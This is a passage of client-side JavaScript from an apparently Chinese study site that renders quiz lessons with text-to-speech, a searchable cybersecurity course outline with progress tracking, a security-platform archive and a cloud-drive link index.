    var box = '<div class="pg-opts">' + opts.map(function (txt, k) {
      var kk = q.t === "j" ? (k === 0 ? "J" : "F") : "ABCD".charAt(k);
      var cls = "pg-o";
      if (done) {
        if (q.a.indexOf(kk) >= 0) cls += " right";
        else if ((st.pick || []).indexOf(kk) >= 0) cls += " wrong";
      } else if ((st.pick || []).indexOf(kk) >= 0) cls += " on";
      return '<button type="button" class="' + cls + '" data-k="' + kk + '">' +
        '<i>' + (q.t === "j" ? (k === 0 ? "✓" : "✗") : "ABCD".charAt(k)) + "</i>" + esc(txt) + "</button>";
    }).join("") + "</div>";
    var foot = "";
    if (q.t === "m" && !done) foot += '<div class="pg-sub"><button type="button" class="btn-line" data-submit="1">提交多选</button></div>';
    if (done) {
      foot += '<div class="pg-fb">' + (st.ok ? "答对" : "答错") +
        ' · 正确答案 ' + q.a.map(function (x) { return x === "J" ? "正确" : x === "F" ? "错误" : x; }).join("") +
        (q.exp ? '<div class="pg-exp">' + esc(q.exp) + "</div>" : "") + "</div>";
    }
    return head + box + foot + "</div>";
  }

  function pgBarPaint() {
    var bar = document.getElementById("pgBar");
    if (!bar || !PG.vol) return;
    var L = (PG.vol.lessons || [])[PG.i];
    if (!L) { bar.innerHTML = ""; return; }
    var qs = L.questions || [], got = 0, right = 0;
    qs.forEach(function (q, qi) {
      var st = PG.sel[L.id + "#" + qi];
      if (st && st.done) { got++; if (st.ok) right++; }
    });
    var s = pgVolStat(PG.vol.id);
    var pct = got ? Math.round(right / got * 100) : 0;
    bar.innerHTML = '<div class="pgb-l"><b>' + esc(PG.vol.title) + "</b><span>第 " + (PG.i + 1) + " / " +
      (PG.vol.lessons || []).length + " 节</span></div>" +
      '<div class="pgb-r"><span>本节 ' + got + "/" + qs.length + "</span>" +
      '<span class="pgb-pct">正确率 ' + pct + "%</span>" +
      '<span class="pgb-all">全卷已练 ' + s.d + " 题 · " + (s.d ? Math.round(s.r / s.d * 100) : 0) + "%</span></div>";
  }

  function pgGo(i) {
    if (!PG.vol) return;
    var ls = PG.vol.lessons || [];
    if (!ls.length) return;
    i = Math.max(0, Math.min(ls.length - 1, i));
    PG.i = i;
    var L = ls[i];
    var pos = pgGet(PG_POS, {});
    pos[PG.vol.id] = i; pgPut(PG_POS, pos);
    /* 本节的判定状态：本次会话优先，其次从记录里恢复（重开页面也看得见对错与解析） */
    var rec = (pgRecAll()[PG.vol.id] || {})[L.id] || {};
    var skip = PG.skip === L.id;
    if (skip) PG.skip = null;
    (L.questions || []).forEach(function (q, qi) {
      var key = L.id + "#" + qi;
      if (PG.sel[key] || skip) return;
      var v = (rec.q || {})["q" + qi];
      if (v) PG.sel[key] = { pick: [], done: true, ok: v === 1 };
    });
    document.getElementById("pgVol").textContent = PG.vol.title;
    document.getElementById("pgCh").textContent = L.no + " " + L.title;
    var h = "";
    if (L.part) h += '<div class="pg-part">' + esc(L.part) + "</div>";
    h += '<h3 class="pg-h3">' + esc(L.title) + "</h3>";
    (L.blocks || []).forEach(function (b) { h += pgBlockHtml(b); });
    if ((L.questions || []).length) {
      h += '<div class="pg-quiz"><div class="pg-qh"><span>本节自测 · ' + L.questions.length + " 题</span>" +
        '<button type="button" class="pg-redo" data-pgredo="1">重做本节</button></div>' +
        L.questions.map(function (q, qi) { return pgQHtml(q, qi, L.id); }).join("") + "</div>";
    }
    var body = document.getElementById("pgBody");
    body.innerHTML = h;
    body.scrollTop = 0;
    pgBarPaint();
    pgTocPaint();
  }

  function pgTocPaint() {
    var box = document.getElementById("pgTocBox");
    if (!box || !PG.vol) return;
    var rec = pgRecAll()[PG.vol.id] || {};
    var html = '<div class="pgt-h">目录 · ' + esc(PG.vol.title) + "</div>";
    var lastPart = null;
    (PG.vol.lessons || []).forEach(function (L, i) {
      if (L.part && L.part !== lastPart) { lastPart = L.part; html += '<div class="pgt-part">' + esc(L.part) + "</div>"; }
      var r = rec[L.id] || {}, qn = (L.questions || []).length;
      var badge = r.d ? '<span class="pgt-b">' + (r.d ? Math.round(r.r / r.d * 100) + "%" : "") + "</span>" : "";
      html += '<button type="button" class="pgt-row' + (i === PG.i ? " on" : "") + '" data-pgi="' + i + '">' +
        '<span class="pgt-no">' + esc(L.no) + "</span><span class=\"pgt-t\">" + esc(L.title) +
        '</span><span class="pgt-n">' + qn + " 题</span>" + badge + "</button>";
    });
    box.innerHTML = '<div class="pgt-wrap">' + html + "</div>";
  }

  function pgToc(show) {
    var box = document.getElementById("pgTocBox");
    if (!box) return;
    box.hidden = show === undefined ? !box.hidden : !show;
  }

  function pgOpen(volId, lessonId) {
    var ov = document.getElementById("pgOv");
    if (!ov) return;
    var boot = function () {
      if (!PG.idx || !(PG.idx.vols || []).length) return;
      volId = volId || PG.idx.vols[0].id;
      var meta = PG.idx.vols.filter(function (v) { return v.id === volId; })[0] || PG.idx.vols[0];
      var show = function () {
        var ls = PG.vol.lessons || [], start = 0;
        if (lessonId) ls.forEach(function (L, i) { if (L.id === lessonId || L.no === lessonId) start = i; });
        else {
          var p = pgGet(PG_POS, {})[PG.vol.id];
          if (typeof p === "number" && p < ls.length) start = p;
        }
        ov.hidden = false;
        document.body.style.overflow = "hidden";
        PG.sel = {};
        pgGo(start);
      };
      if (PG.vol && PG.vol.id === meta.id) { show(); return; }
      fetch(BASE + "data/passage/" + meta.file + "?v=" + Date.now())
        .then(function (r) { return r.json(); })
        .then(function (d) { PG.vol = d; show(); })
        .catch(function () {});
    };
    if (PG.idx) { boot(); return; }
    fetch(BASE + "data/passage/index.json?v=" + Date.now())
      .then(function (r) { return r.json(); })
      .then(function (d) { PG.idx = d; boot(); })
      .catch(function () {});
  }

  function pgClose() {
    var ov = document.getElementById("pgOv");
    if (ov) ov.hidden = true;
    pgToc(false);
    if (document.body.style.overflow === "hidden") document.body.style.overflow = "";
  }

  function pgAnswer(el, k) {
    var q = el.closest ? el.closest(".pg-q") : null;
    if (!q || !PG.vol) return;
    var qi = parseInt(q.getAttribute("data-q"), 10);
    var L = (PG.vol.lessons || [])[PG.i];
    if (!L) return;
    var item = (L.questions || [])[qi];
    if (!item) return;
    var key = L.id + "#" + qi;
    var st = PG.sel[key] || { pick: [], done: false };
    if (st.done) return;
    if (item.t === "m") {
      var at = st.pick.indexOf(k);
      if (at >= 0) st.pick.splice(at, 1); else st.pick.push(k);
      st.pick.sort();
      PG.sel[key] = st;
      var box = q.querySelector(".pg-opts");
      if (box) {
        [].forEach.call(box.querySelectorAll(".pg-o"), function (b) {
          b.classList.toggle("on", st.pick.indexOf(b.getAttribute("data-k")) >= 0);
        });
      }
      return;
    }
    st.pick = [k];
    st.done = true;
    st.ok = item.a.length === 1 && item.a[0] === k;
    PG.sel[key] = st;
    pgMark(PG.vol.id, L.id, qi, st.ok);
    var wrap = document.createElement("div");
    wrap.innerHTML = pgQHtml(item, qi, L.id);
    var fresh = wrap.firstChild;
    q.parentNode.replaceChild(fresh, q);
    pgBarPaint();
    pgTocPaint();
  }

  function pgSubmit(el) {
    var q = el.closest ? el.closest(".pg-q") : null;
    if (!q || !PG.vol) return;
    var qi = parseInt(q.getAttribute("data-q"), 10);
    var L = (PG.vol.lessons || [])[PG.i];
    var item = L && (L.questions || [])[qi];
    if (!item) return;
    var key = L.id + "#" + qi, st = PG.sel[key] || { pick: [], done: false };
    if (!st.pick.length || st.done) return;
    st.done = true;
    st.ok = st.pick.join("") === item.a.slice().sort().join("");
    PG.sel[key] = st;
    pgMark(PG.vol.id, L.id, qi, st.ok);
    var wrap = document.createElement("div");
    wrap.innerHTML = pgQHtml(item, qi, L.id);
    q.parentNode.replaceChild(wrap.firstChild, q);
    pgBarPaint();
    pgTocPaint();
  }

  /* 听本节：只念题干 + 正确答案（就是"背题模式"的听法），声音走站内自带 TTS */
  function pgSay() {
    var L = PG.vol && (PG.vol.lessons || [])[PG.i];
    if (!L) return;
    if (!window.TTSLocal) return;
    if (TTSLocal.ready && !TTSLocal.ready() && TTSLocal.boot) TTSLocal.boot();
    var buf = [L.title];
    (L.questions || []).forEach(function (q, i) {
      buf.push("第" + (i + 1) + "题。" + q.q);
      if (q.t === "j") buf.push("答案" + (q.a[0] === "J" ? "正确" : "错误"));
      else {
        buf.push("正确答案" + q.a.join(""));
        buf.push(q.a.map(function (k) {
          var at = "ABCD".indexOf(k);
          return at >= 0 && q.o && q.o[at] ? q.o[at] : "";
        }).filter(Boolean).join("；"));
      }
    });
    var rate = Math.max(0.25, Math.min(8, Number((TTS.opt && TTS.opt.rate) || 1)));
    var text = buf.join("。");
    var btn = document.getElementById("pgSay");
    var speak = function () {
      try { TTSLocal.speak(text, { rate: rate }); } catch (e) {}
      if (btn) btn.textContent = "听题";
    };
    /* 第一次要装引擎（模型随站点走），装完直接接着念，别让人再点一次 */
    if (TTSLocal.ready && !TTSLocal.ready()) {
      if (btn) btn.textContent = "准备中…";
      try {
        var pr = TTSLocal.boot();
        if (pr && pr.then) pr.then(speak, function () { if (btn) btn.textContent = "听题"; });
        else speak();
        return;
      } catch (e) { if (btn) btn.textContent = "听题"; }
    }
    speak();
  }

  function pgBind() {
    var ov = document.getElementById("pgOv");
    if (!ov) return;
    var x = document.getElementById("pgExit");
    if (x) x.addEventListener("click", pgClose);
    var tb = document.getElementById("pgTocBtn");
    if (tb) tb.addEventListener("click", function () { pgToc(); });
    var sy = document.getElementById("pgSay");
    if (sy) sy.addEventListener("click", pgSay);
    var sx = document.getElementById("pgSayX");
    if (sx) sx.addEventListener("click", function () { try { if (window.TTSLocal) TTSLocal.stop(); } catch (e) {} });
    ov.addEventListener("click", function (e) {
      var t = e.target;
      if (t && t.id === "pgTocBox") { pgToc(false); return; }
      var row = t.closest ? t.closest("[data-pgi]") : null;
      if (row) { pgGo(parseInt(row.getAttribute("data-pgi"), 10)); pgToc(false); return; }
      var redo = t.closest ? t.closest("[data-pgredo]") : null;
      if (redo) {
        if (PG.vol) {
          var L = (PG.vol.lessons || [])[PG.i];
          if (L) {
            Object.keys(PG.sel).forEach(function (k) { if (k.indexOf(L.id + "#") === 0) delete PG.sel[k]; });
            PG.skip = L.id;          /* 这一次不从记录恢复，重做就是重做 */
          }
        }
        pgGo(PG.i);
        return;
      }
      var sub = t.closest ? t.closest("[data-submit]") : null;
      if (sub) { pgSubmit(sub); return; }
      var o = t.closest ? t.closest(".pg-o") : null;
      if (o) { pgAnswer(o, o.getAttribute("data-k")); return; }
      var b = t.closest ? t.closest("[data-pg]") : null;
      if (!b) return;
      var a = b.getAttribute("data-pg");
      if (a === "prev") pgGo(PG.i - 1);
      else if (a === "next") pgGo(PG.i + 1);
    });
    document.addEventListener("keydown", function (ev) {
      if (ov.hidden) return;
      if (ev.target && /INPUT|TEXTAREA|SELECT/.test(ev.target.tagName)) return;
      var k = ev.key;
      if (k === "Escape") { ev.preventDefault(); if (!document.getElementById("pgTocBox").hidden) pgToc(false); else pgClose(); }
      else if (k === "ArrowLeft" || k === "PageUp") { ev.preventDefault(); pgGo(PG.i - 1); }
      else if (k === "ArrowRight" || k === "PageDown") { ev.preventDefault(); pgGo(PG.i + 1); }
    });
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", pgBind);
  else pgBind();
  window.__LD_OPEN_PG = pgOpen;
  window.__LD_PG_STAT = pgVolStat;

  /* ================= 网安大纲（2026-12-21） =================
     网盾大师课 V7.0 的 2494 个节点：8 阶段 → 17 模块 → 章节 → 知识点。
     默认只铺模块卡，点开才渲染那一棵；勾选记本机，能按模块/阶段看进度。 */
  var SEC_DONE = "ld.sec.done";
  var SEC = { idx: null, byId: null, kids: null, modOf: null, open: {}, q: "", t: 0 };

  function secDoneAll() { return pgGet(SEC_DONE, {}); }

  function secBoot(cb) {
    if (SEC.idx) { cb(); return; }
    fetch(BASE + "data/security/outline.json?v=" + Date.now())
      .then(function (r) { return r.json(); })
      .then(function (d) {
        SEC.idx = d;
        SEC.byId = {}; SEC.kids = {}; SEC.modOf = {};
        (d.nodes || []).forEach(function (n) {
          SEC.byId[n[0]] = n;
          var p = n[1] == null ? "_root" : String(n[1]);
          (SEC.kids[p] = SEC.kids[p] || []).push(n);
        });
        (d.nodes || []).forEach(function (n) {
          if (n[2] !== 1) return;
          (function walk(id) {
            SEC.modOf[id] = n[0];
            (SEC.kids[String(id)] || []).forEach(function (c) { walk(c[0]); });
          })(n[0]);
        });
        cb();
      }).catch(function () {});
  }

  function secCount(id, done) {
    var c = 0, stack = [String(id)];
    while (stack.length) {
      var k = stack.pop();
      (SEC.kids[k] || []).forEach(function (n) {
        if (n[2] >= 3 && (!done || done[n[0]])) c++;
        stack.push(String(n[0]));
      });
    }
    return c;
  }

  function secSubHtml(id, done) {
    return (SEC.kids[String(id)] || []).map(function (n) {
      var nid = n[0], lv = n[2], title = esc(n[3]);
      var has = (SEC.kids[String(nid)] || []).length > 0;
      if (lv === 2) {
        return '<details class="sec-ch"><summary><span class="sec-ch-t">' + title +
          '</span><small>' + secCount(nid) + "</small></summary>" + secSubHtml(nid, done) + "</details>";
      }
      if (lv >= 3 && has) {
        return '<div class="sec-node"><label class="sec-leaf h"><input type="checkbox" data-sid="' + nid + '"' +
          (done[nid] ? " checked" : "") + '><span>' + title + "</span></label>" +
          '<div class="sec-subs">' + secSubHtml(nid, done) + "</div></div>";
      }
      if (lv >= 3) {
        return '<label class="sec-leaf"><input type="checkbox" data-sid="' + nid + '"' +
          (done[nid] ? " checked" : "") + "><span>" + title + "</span></label>";
      }
      return secSubHtml(nid, done);
    }).join("");
  }

  function secModHtml(m, done, phaseCode) {
    var total = secCount(m.id), got = secCount(m.id, done);
    var pct = total ? Math.round(got / total * 100) : 0;
    var op = !!SEC.open[m.id];
    return '<div class="secmod' + (op ? " open" : "") + '" data-mod="' + m.id + '">' +
      '<button type="button" class="secmod-h" data-secmod="' + m.id + '">' +
      '<span class="secmod-n">' + esc(m.title) + "</span>" +
      '<span class="secmod-c">' + got + " / " + total + "</span>" +
      '<span class="secmod-b"><i style="width:' + pct + '%"></i></span></button>' +
      (op ? '<div class="secmod-bd">' + secSubHtml(m.id, done) + "</div>" : "") +
      "</div>";
  }

  function secPhasePct(p, done) {
    var total = 0, got = 0;
    p.modules.forEach(function (m) { total += secCount(m.id); got += secCount(m.id, done); });
    return { total: total, got: got, pct: total ? Math.round(got / total * 100) : 0 };
  }

  function secTreePaint() {
    var box = document.getElementById("secTree");
    if (!box || !SEC.idx) return;
    var done = secDoneAll();
    var q = SEC.q.trim();
    if (q) {
      var hits = [], low = q.toLowerCase(), flat = low.replace(/\s+/g, "");
      (SEC.idx.nodes || []).forEach(function (n) {
        if (n[2] < 3) return;
        var t = String(n[3]).toLowerCase();
        /* 两种比法都算命中：原样的和去空格的（"SQL 注入" 与 "SQL注入" 都得搜到） */
        if (t.indexOf(low) < 0 && t.replace(/\s+/g, "").indexOf(flat) < 0) return;
        hits.push(n);
      });
      if (!hits.length) { box.innerHTML = '<div class="vnote">没搜到「' + esc(q) + "」，换个词试试。</div>"; return; }
      var cap = hits.slice(0, 120);
      box.innerHTML = '<div class="sect-hit">命中 <b>' + hits.length + "</b> 个知识点" +
        (hits.length > 120 ? "，先显示前 120 个，把词写细一点更准" : "") + "</div>" +
        cap.map(function (n) {
          var mid = SEC.modOf[n[0]], mn = mid && SEC.byId[mid] ? SEC.byId[mid][3] : "";
          return '<button type="button" class="sec-hit" data-hitmod="' + mid + '" data-hitsid="' + n[0] + '"><span>' + esc(n[3]) +
            "</span><small>" + esc(mn) + "</small></button>";
        }).join("");
      return;
    }
    box.innerHTML = SEC.idx.phases.map(function (p) {
      var s = secPhasePct(p, done);
      return '<div class="secstage" id="sec-' + p.code + '">' +
        '<div class="secstage-h"><div class="sect-t"><b>' + p.code + "</b><span>" + esc(p.name) + "</span></div>" +
        '<div class="sect-prog"><i style="width:' + s.pct + '%"></i></div>' +
        '<small class="mono">' + s.got + " / " + s.total + "</small></div>" +
        '<div class="secstage-mods">' + p.modules.map(function (m) { return secModHtml(m, done, p.code); }).join("") + "</div>" +
        "</div>";
    }).join("");
  }

  function secProgPaint() {
    var el = document.getElementById("secProg");
    if (!el || !SEC.idx) return;
    var done = secDoneAll(), got = 0, total = 0;
    SEC.idx.phases.forEach(function (p) { var s = secPhasePct(p, done); got += s.got; total += s.total; });
    el.textContent = "已勾 " + got + " / " + total + " 点 · " + (total ? Math.round(got / total * 100) : 0) + "%";
  }

  function secPlatPaint() {
    var box = document.getElementById("secPlat");
    if (!box || box.getAttribute("data-done")) return;
    box.setAttribute("data-done", "1");
    Promise.all([
      fetch(BASE + "data/security/platforms.json?v=" + Date.now()).then(function (r) { return r.json(); }),
      fetch(BASE + "data/security/archive.json?v=" + Date.now()).then(function (r) { return r.json(); })
        .catch(function () { return null; })
    ]).then(function (a) {
      var plat = a[0], arch = a[1], map = {};
      if (arch && arch.items) arch.items.forEach(function (it) { map[it.url] = it; });
      box.innerHTML = (plat.groups || []).map(function (g) {
        var got = g.items.filter(function (it) { return map[it.url]; }).length;
        return '<div class="secg"><div class="secg-h"><b>' + esc(g.name) + "</b><span>" + g.items.length +
          " 个 · 存了 " + got + " 份</span></div>" +
          '<div class="secg-tip">' + esc(g.hint) + "</div>" +
          '<div class="secg-list">' + g.items.map(function (it) {
            var r = map[it.url], line = r ? (r.desc || String(r.brief || "").slice(0, 110)) : "";
            return '<details class="secg-i"><summary><b>' + esc(it.name) + "</b><small>" + esc(it.org) +
              " · " + esc(it.tag) + '</small><i>' + esc(line) + "</i></summary>" +
              '<div class="arch-bd"><p>' + (r && r.brief ? esc(r.brief) : "这一家没抓到正文，只留入口。") + "</p>" +
              (r ? '<div class="arch-meta">抓于 ' + esc(r.fetched || "-") +
                (r.bytes ? " · " + r.bytes + " 字节" : "") + (r.error ? " · " + esc(r.error) : "") + "</div>" : "") +
              '<a class="arch-go" href="' + esc(it.url) + '" target="_blank" rel="noopener">打开原站</a></div></details>';
          }).join("") + "</div></div>";
      }).join("");
      var rb = document.getElementById("secRaw");
      if (rb && arch && arch.raw && arch.raw.length) {
        rb.innerHTML = '<div class="secg"><div class="secg-h"><b>原文存档</b><span>' + arch.raw.length +
          " 份 · 抓于 " + esc(arch.fetched || "") + "</span></div>" +
          '<div class="secg-tip">整页原文存在本仓库 data/security/raw，站内点开就是当时的样子；对方改版、关站、被墙，这一份都还在。</div>' +
          '<div class="secg-list">' + arch.raw.map(function (r) {
            var nm = String(r.file || "").split("/").pop();
            return '<a class="secg-i arc" href="' + BASE + esc(r.file) + '" target="_blank" rel="noopener"><b>' +
              esc(r.title || nm) + "</b><small>" + esc(nm) + " · " + (r.bytes || 0) + " 字节 · sha1 " +
              esc(r.sha1 || "") + '</small><i>' + esc(String(r.desc || r.brief || "").slice(0, 90)) + "</i></a>";
          }).join("") + "</div></div>";
      }
    }).catch(function () {});
  }

  function secRender() {
    var d = SEC.idx;
    if (!d) return;
    var st = d.stats || {};
    var stat = document.getElementById("secStat");
    if (stat) {
      stat.innerHTML = [[st.phases, "阶段"], [st.modules, "模块"], [st.topics, "知识点"], [st.ai, "AI 相关点"]]
        .map(function (x) { return "<div><b>" + x[0] + "</b><span>" + x[1] + "</span></div>"; }).join("");
    }
    var ph = document.getElementById("secPhases");
    if (ph) {
      ph.innerHTML = d.phases.map(function (p) {
        return '<button type="button" class="secp" data-secp="' + p.code + '"><b>' + p.code + "</b>" +
          "<span>" + esc(p.name) + "</span><small>" + p.modules.length + " 模块 · " + p.count + " 点</small></button>";
      }).join("");
    }
    secTreePaint();
    secProgPaint();
    secPlatPaint();
  }

  function secBind() {
    var root = document.getElementById("security");
    if (!root) return;
    root.addEventListener("click", function (e) {
      var t = e.target;
      var chip = t.closest ? t.closest("[data-secp]") : null;
      if (chip) {
        if (SEC.q) { SEC.q = ""; var si = document.getElementById("secSearch"); if (si) si.value = ""; secTreePaint(); }
        var go = document.getElementById("sec-" + chip.getAttribute("data-secp"));
        if (go) go.scrollIntoView({ behavior: "smooth", block: "start" });
        return;
      }
      var mh = t.closest ? t.closest("[data-secmod]") : null;
      if (mh) {
        var id = mh.getAttribute("data-secmod");
        if (SEC.open[id]) delete SEC.open[id]; else SEC.open[id] = 1;
        var card = mh.parentNode;
        var mod = null;
        SEC.idx.phases.forEach(function (p) {
          p.modules.forEach(function (m) { if (String(m.id) === String(id)) mod = m; });
        });
        if (mod) card.outerHTML = secModHtml(mod, secDoneAll());
        return;
      }
      var hit = t.closest ? t.closest("[data-hitmod]") : null;
      if (hit) {
        var mid = hit.getAttribute("data-hitmod"), sid = hit.getAttribute("data-hitsid");
        SEC.q = ""; var inp = document.getElementById("secSearch"); if (inp) inp.value = "";
        SEC.open[mid] = 1;
        secTreePaint();
        /* 展开后把命中的那条滚到眼前，并标一下，别让人自己在 241 行里找 */
        setTimeout(function () {
          var cbx = document.querySelector('.sec-leaf input[data-sid="' + sid + '"]');
          if (!cbx) return;
          var lab = cbx.parentNode;
          if (lab && lab.className.indexOf("found") < 0) lab.className += " found";
          if (lab) lab.scrollIntoView({ behavior: "smooth", block: "center" });
          if (lab) setTimeout(function () { lab.className = lab.className.replace(/\s*found/, ""); }, 2600);
        }, 60);
        return;
      }
      if (t.id === "secClear") {
        if (SEC.q) { SEC.q = ""; var s2 = document.getElementById("secSearch"); if (s2) s2.value = ""; secTreePaint(); return; }
        var allOpen = SEC.idx.phases.every(function (p) { return p.modules.every(function (m) { return SEC.open[m.id]; }); });
        SEC.open = {};
        if (!allOpen) SEC.idx.phases.forEach(function (p) { p.modules.forEach(function (m) { SEC.open[m.id] = 1; }); });
        secTreePaint();
      }
    });
    root.addEventListener("change", function (e) {
      var cb = e.target;
      if (!cb || !cb.getAttribute || !cb.getAttribute("data-sid")) return;
      var done = secDoneAll();
      if (cb.checked) done[cb.getAttribute("data-sid")] = 1;
      else delete done[cb.getAttribute("data-sid")];
      pgPut(SEC_DONE, done);
      /* 只改数字，不重绘整棵树——勾一行就滚走的体验太差 */
      var card = cb.closest ? cb.closest(".secmod") : null;
      if (card) {
        var id = card.getAttribute("data-mod"), m = null;
        SEC.idx.phases.forEach(function (p) { p.modules.forEach(function (x) { if (String(x.id) === String(id)) m = x; }); });
        if (m) {
          var tot = secCount(m.id), got = secCount(m.id, done), pct = tot ? Math.round(got / tot * 100) : 0;
          var ct = card.querySelector(".secmod-c"), bb = card.querySelector(".secmod-b i");
          if (ct) ct.textContent = got + " / " + tot;
          if (bb) bb.style.width = pct + "%";
        }
      }
      var stage = cb.closest ? cb.closest(".secstage") : null;
      if (stage) {
        var code = stage.id.replace("sec-", ""), ph = null;
        SEC.idx.phases.forEach(function (p) { if (p.code === code) ph = p; });
        if (ph) {
          var s = secPhasePct(ph, done);
          var bar = stage.querySelector(".sect-prog i"), lab = stage.querySelector(".secstage-h small");
          if (bar) bar.style.width = s.pct + "%";
          if (lab) lab.textContent = s.got + " / " + s.total;
        }
      }
      secProgPaint();
    });
    var si = document.getElementById("secSearch");
    if (si) si.addEventListener("input", function () {
      clearTimeout(SEC.t);
      var v = si.value;
      SEC.t = setTimeout(function () { SEC.q = v; secTreePaint(); }, 220);
    });
    /* 独立页 /m/security/ 进来时如果模块未激活，等路由切过去再拉数据 */
    if ((location.hash || "").replace("#", "") === "security" || window.__LD_ENTRY_MOD__) secBoot(secRender);
    /* /m/<mod>/ 的入口脚本、路由可能都排在 app.js 之后，隔两拍按视图兜底再兜一次 */
    [260, 900, 1800].forEach(function (ms) {
      setTimeout(function () {
        if (SEC.idx) return;
        var dv = document.body.getAttribute("data-view") || "";
        if (dv === "security" || window.__LD_ENTRY_MOD__ || (location.hash || "").indexOf("security") >= 0) secBoot(secRender);
      }, ms);
    });
    window.addEventListener("hashchange", function () {
      if ((location.hash || "").indexOf("security") >= 0) secBoot(secRender);
    });
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", secBind);
  else secBind();
  window.__LD_OPEN_SEC = function () { secBoot(secRender); };

  /* ================= 云盘资料（2026-12-21） =================
     班级云库里有几份文件，正文塞的是别人的网盘分享。清单抽出来存站内，
     链接、提取码照原文抄；原件在别人盘上，失效正常。 */
  var CLOUD = { d: null, cat: "all", q: "", t: 0 };
  var CL_KIND = {
    baidu: ["百度", "k-baidu"], quark: ["夸克", "k-quark"], kdocs: ["金山", "k-kdocs"],
    ali: ["阿里", "k-ali"], p123: ["123", "k-123"], c189: ["天翼", "k-c189"],
    uc: ["UC", "k-uc"], lanzou: ["蓝奏", "k-lanzou"], weiyun: ["微云", "k-weiyun"],
    xunlei: ["迅雷", "k-xunlei"], caiyun: ["移动", "k-caiyun"]
  };

  function clBoot(cb) {
    if (CLOUD.d) { cb(); return; }
    fetch(BASE + "data/cloud/links.json?v=" + Date.now())
      .then(function (r) { return r.json(); })
      .then(function (d) { CLOUD.d = d; cb(); })
      .catch(function () {});
  }

  /* 已经把包拆开、清单存进站内的那几包：DATA.xpan 随 data/bank.js 一起来了 */
  function clXpan() {
    if (typeof DATA !== "undefined" && DATA && DATA.xpan && DATA.xpan.packs) return DATA.xpan;
    return null;
  }

  function clPackUrls() {
    var xp = clXpan(), m = {};
    if (!xp) return m;
    xp.packs.forEach(function (p) {
      if (!p.url) return;
      m[p.url] = 1;
      m[String(p.url).split("?")[0]] = 1;
    });
    return m;
  }

  function clPacksPaint() {
    var box = document.getElementById("clPacks");
    if (!box) return;
    var xp = clXpan();
    if (!xp) { box.innerHTML = '<div class="vnote">包内清单还没随站发布，往下只有链接索引。</div>'; return; }
    var st = xp.stats || {};
    box.innerHTML = '<div class="cl-gh"><b>拆开过的 ' + (st.packs || xp.packs.length) + " 包</b><span class=\"mono\">" +
      (st.items || 0) + " 项清单 · 抓存于 " + esc(xp.fetched || "") + "</span></div>" +
      xp.packs.map(function (p) {
        var badge = p.platform === "baidu" ? "百度网盘" : p.platform === "quark" ? "夸克网盘" : "金山文档";
        if (p.skip || p.need_login) {
          return '<div class="xp off"><div class="xp-t"><b>' + esc(p.name) + "</b><small>" + badge + "</small></div>" +
            '<div class="xp-note">' + esc(p.note || "打不开，只留链接") + "</div>" +
            '<a class="xp-a" href="' + esc(p.url) + '" target="_blank" rel="noopener">打开分享页</a></div>';
        }
        var list = (p.files || []).map(function (f) {
          return '<div class="xp-row"><span>' + (f.dir ? "▸ " : "") + esc(f.n) + "</span><small>" + esc(f.s) + "</small></div>";
        }).join("");
        return '<details class="xp"><summary><div class="xp-t"><b>' + esc(p.name) + "</b><small>" + badge + " · " +
          (p.count || (p.files || []).length) + " 项" + (p.pwd ? " · 提取码 " + esc(p.pwd) : "") + "</small></div></summary>" +
          '<div class="xp-bd">' + (p.note ? '<div class="xp-note">' + esc(p.note) + "</div>" : "") +
          '<div class="xp-list">' + list + "</div>" +
          '<div class="xp-foot"><a class="xp-a" href="' + esc(p.url) + '" target="_blank" rel="noopener">打开分享页</a>' +
          (p.raw ? ' <a class="xp-a" href="' + BASE + esc(p.raw) + '" target="_blank" rel="noopener">清单原文</a>' : "") +
          "</div></div></details>";
      }).join("");
  }

  function clPaint() {
    var d = CLOUD.d;
    if (!d) return;
    var list = d.items || [], st = d.stats || {}, kn = st.kinds || {};
    clPacksPaint();
    var pu = clPackUrls();
    var rest = list.filter(function (it) {
      return !pu[it.url] && !pu[String(it.url || "").split("?")[0]];
    });
    var xp = clXpan(), xst = (xp && xp.stats) || {};
    var sb = document.getElementById("clStat");
    if (sb) {
      sb.innerHTML = [[xst.packs || 0, "包已拆清单"], [xst.items || 0, "项文件清单"],
                      [rest.length, "条只留链接"], [d.sources ? d.sources.length : 0, "份来源文件"]]
        .map(function (x) { return "<div><b>" + x[0] + "</b><span>" + x[1] + "</span></div>"; }).join("");
    }
    var box = document.getElementById("clList");
    if (!box) return;
    var q = CLOUD.q.trim().toLowerCase();
    var arr = rest.filter(function (it) {
      if (CLOUD.cat !== "all" && it.cat !== CLOUD.cat) return false;
      if (!q) return true;
      var hay = (it.name + " " + (it.kindname || "") + " " + (it.srcName || "")).toLowerCase();
      return hay.indexOf(q) >= 0;
    });
    var su = document.getElementById("clSub");
    if (su) su.style.display = rest.length ? "" : "none";
    if (!arr.length) { box.innerHTML = '<div class="vnote">没有匹配的条目，换个词试试。</div>'; return; }    box.innerHTML = arr.map(function (it) {
      var kk = CL_KIND[it.kind] || [it.kindname || "链接", "k-other"];
      var srcName = String(it.srcName || "").replace(/\.(docx|DOCX|doc|DOC)$/, "");
      return '<div class="cl-i"><span class="cl-k ' + kk[1] + '">' + esc(kk[0]) + "</span>" +
        '<div class="cl-m"><b>' + esc(it.name) + "</b><small>" +
        (srcName ? "出自 " + esc(srcName) : "云库清单") + "</small></div>" +
        '<div class="cl-a">' +
        (it.pwd ? '<button type="button" class="cl-code" data-copy="' + esc(it.pwd) + '">码 ' + esc(it.pwd) + "</button>" : "") +
        '<a class="cl-go" href="' + esc(it.url) + '" target="_blank" rel="noopener">打开</a></div></div>';
    }).join("");
    var src = document.getElementById("clSrc");
    if (src && d.sources) {
      src.innerHTML = '<div class="secg-h"><b>这些是从哪几份文件里挖出来的</b><span>' + d.sources.length +
        " 份 · 更新 " + esc(d.updated || "") + "</span></div>" +
        '<div class="secg-list">' + d.sources.map(function (s) {
          return '<div class="secg-i"><b>' + esc(String(s.name || s.id).replace(/\.(docx|DOCX|doc)$/, "")) +
            "</b><small>" + esc(s.path || "") + " · " + s.count + " 条</small></div>";
        }).join("") + "</div>";
    }
  }

  function clBind() {
    var root = document.getElementById("cloud");
    if (!root) return;
    clPacksPaint();  /* 包清单在 DATA.xpan 里，不用等 fetch */
    root.addEventListener("click", function (e) {
      var t = e.target;
      var cp = t.closest ? t.closest("[data-copy]") : null;
      if (cp) {
        var code = cp.getAttribute("data-copy");
        var ok = function () {
          cp.textContent = "已复制 " + code;
